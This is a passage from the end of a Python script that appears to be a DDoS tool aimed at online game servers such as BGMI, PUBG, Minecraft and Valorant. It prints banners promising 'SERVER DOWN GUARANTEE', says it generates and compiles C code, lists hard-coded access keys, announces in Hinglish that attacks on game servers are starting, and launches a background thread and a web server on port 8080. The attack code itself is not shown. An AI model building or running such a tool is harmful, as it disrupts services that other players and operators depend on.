    print_color("🎮 SUPPORTED: BGMI, PUBG, Minecraft, CS:GO, GTA V, Fortnite, Valorant, etc.", Colors.CYAN)
    print_color("📦 C FILE AUTO GENERATE + COMPILE", Colors.CYAN)
    print_color("🎯 667+ FPS GUARANTEE", Colors.GREEN)
    print_color("💀 SERVER DOWN GUARANTEE", Colors.RED)
    print("=" * 70)
    print_color("🔑 KEY: 1999, admin123, test123", Colors.YELLOW)
    print("=" * 70)
    print_color("⏳ HAR GAME KE SERVER PAR ATTACK STARTING...", Colors.CYAN)
    print("=" * 70)
    
    threading.Thread(target=auto_start, daemon=True).start()
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)